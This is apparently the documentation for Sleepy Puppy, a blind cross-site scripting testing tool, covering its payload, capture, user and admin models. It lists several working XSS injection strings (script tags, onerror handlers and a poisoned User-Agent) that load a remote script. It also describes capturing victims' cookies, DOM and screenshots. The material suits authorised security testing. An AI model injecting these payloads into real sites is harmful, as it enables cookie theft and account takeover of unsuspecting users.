#Models
This section describes the models within Sleepy Puppy and how they interact together.  For an end-to-end example on using Sleepy Puppy, see the Tutorial section.

## Payloads
Payloads are where you specify what and how you are testing the application. You provide some simple metadata as well as a placeholder where the application will automatically inject the JavaScript(s) configured for that payload.  By default, all Payloads are configured to use the Default JavaScript, which collects metadata and a screenshot where the Payload executes.

###Viewing Payloads

![Payload View](http://i.imgur.com/5my7wHi.png)

The Payload view is a collection of all of the Paylods you have created for testing blind cross-site scripting. Payloads that have Captures will have a "Yes" in the Captured column.

You will notice the Snooze and Run Once icons in the Payload view.  If a Payload is "Snoozed", it will not execute any JavaScript if the Payload is executed.  If a Payload is set to "Run Once", the Payload will only execute JavaScript one time before disabling JavaScript execution.  

###Creating Payloads

![Payload](http://i.imgur.com/glwtsyc.png)

Payloads are the actual strings you will inject in applications to load JavaScripts to facilitate a capture.  Let's walk through each configuration option for Payloads:

####Javascripts
A number of Javascripts ship with Sleepy Puppy.  Here you can 'chain' JavaScripts together, where they will execute in order.  It should be noted that JavaScripts with Asynchronous calls may execute at different times than the order which they are evaluated.  You may define your own custom JavaScripts as well.  If you are curious on logging arbitrary data, take a look at the source code for the "Generic Collector: IP Address" JavaScript.

####Payload
Sleepy puppy provides a few basic XSS Payloads you can use for testing.  They are enumerated below:

```
'<script src=$1></script>'
'</script><script src=$1>'
'&lt;script src=$1&gt;&lt;/script&gt;
'&lt;/script&gt;&lt;script src=$1&gt;'
'" onload="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);" garbage="'
"""'"><img src=x onerror="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);">"""
"""Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2228.0 Safari/537.36 '"><img src=x onerror="var s=document.createElement('script');s.src='$1';document.getElementsByTagName('head')[0].appendChild(s);">"""
```

When creating Payloads, provide the Payload string. Use the $1 placeholder for the payload so Sleepy Puppy can automatically inject a Payload identifier and the JavaScript loader. 

Next, copy the Payload from the Payload View and inject it in the application you are testing.  

####URL 
*optional
URL can be a useful way to keep track of where you are testing the Payload.  Depending on your use case you may find tracking to be easier by simply creating an Assessment for a group of Payloads but Sleepy Puppy provides you some flexibility on approach.  

####Method
*optional
You can also specify the HTTP method of the URL you are testing.  

####Parameter
*optional
An optional field to specify what parameter this payload was tested in.

####Snooze
The `Snooze` Boolean will stop captures for this Payload.  This may be useful if you have injected in an application that is getting a ton of traffic and you would like to stop notifications and/or data collection.  

####Run Once
The `Run Once` Boolean will only run once for the triggered Payload.  This may be useful for a site where you only want to demonstrate cross-site scripting but not collect a bunch of informations on users that trigger the XSS execution.  

If a Payload has already executed and this option wasn't enabled, it will not fire if it is then enabled.  This functionality works by checking the Database and will not execute any JavaScripts if it finds 1 or more Captures associated with the Payload.  

####Assessments
Here you can configure N number of assessments to organize your workflows as well as subscribe to email notifications when a Payload fires.  

## Captures
Captures are where you can view all of the triggered cross-site scripting events.  

###Viewing Captures###
![Capture View](http://i.imgur.com/6Uq4fEE.png "Capture View")
After Sleepy Puppy collects a Capture, you can view a table containing the Captures.  We can see the URL, User Agent, Cookies, DOM, and a Screenshot associated with the capture.  

You can examine the captured cookies by clicking "View Cookies":

![Cookie View](http://i.imgur.com/6SRqsHB.png"Cookie View")

As well as the DOM, which also hightlights where in the code your payload was executed:

![DOM View](http://i.imgur.com/ddOkzIm.png "DOM View")

*NOTE*: The DOM will not highlight dynamic payloads (payloads that change/rewrite the DOM before execution).  

##Users##
The User model allows you to specify email notifications for specific assessments.  A user can subscribe to notifications for multiple assessments.

###User View###
![User View](http://i.snag.gy/mG4wQ.jpg "User View")

There are two users in this example that will receive notifications when a capture is received for a particular assessment(s).

###Create User###
![Create User](http://i.snag.gy/1q38H.jpg "Create User")

Simply specify your email address and what assessments (if any) you would like to receive notifications for.  

## Admin

Admin is where you can setup how user access to sleepy puppy. All users who are a member of the Admin model have the same permissions.

### Admin View
The Admin view lists the members who have access to sleepy puppy. In addition, an API key is generated that must be used to access the API.

![Admin View](http://i.snag.gy/vBtoN.jpg)

### Create an Admin Account

There are two ways to create an admin account. The first is via command line:

`python manage.py create_login`

The second is via the Admin page (once you are authenticated):

![new admin](http://i.snag.gy/t7cvX.jpg)